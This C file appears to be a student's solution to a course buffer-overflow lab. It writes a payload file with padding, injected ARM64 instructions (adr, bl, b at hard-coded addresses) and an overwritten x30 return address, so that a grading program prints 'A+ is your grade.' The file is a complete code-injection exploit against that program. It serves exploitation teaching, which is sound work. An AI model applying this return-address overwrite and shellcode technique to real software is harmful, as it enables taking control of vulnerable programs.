/*--------------------------------------------------------------------*/
/* createdataAplus.c                                                  */
/* Author: Vincent Liu, Rashmiya Hasan                                */
/*--------------------------------------------------------------------*/

#include <stdio.h>
#include "miniassembler.h"


int main() {
    FILE* psFile;
    unsigned int adrCode;
    unsigned int branchlinkCode;
    unsigned int branchCode;
    unsigned long targetAddr = 0x42006c;
    int buffer;
    char name[] = "Vince & Rash";
    char grade[] = "A+ is your grade.";

    psFile = fopen("dataAplus", "w");

    fwrite(&name, sizeof(char), sizeof name, psFile);
    fwrite(&grade, sizeof(char), sizeof grade, psFile);

    for (buffer = 13; buffer < 20; buffer++) {
        fputc(0x41, psFile);
    }
    
    adrCode = MiniAssembler_adr(0, 0x420065, 0x420077);
    fwrite(&adrCode, sizeof(unsigned int), 1, psFile);

    branchlinkCode = MiniAssembler_bl(0x400670, 0x42007b);
    fwrite(&branchlinkCode, sizeof(unsigned int), 1, psFile);

    branchCode = MiniAssembler_b(0x4008b0, 0x42007f);
    fwrite(&branchCode, sizeof(unsigned int), 1, psFile);

    for (buffer = 43; buffer < 48; buffer++) {
        fputc('A', psFile);
    }

    /*writes the new x30 address into the 48th byte*/
    fwrite(&targetAddr, sizeof(unsigned long), 1, psFile);

    fclose(psFile);

    return 0;
}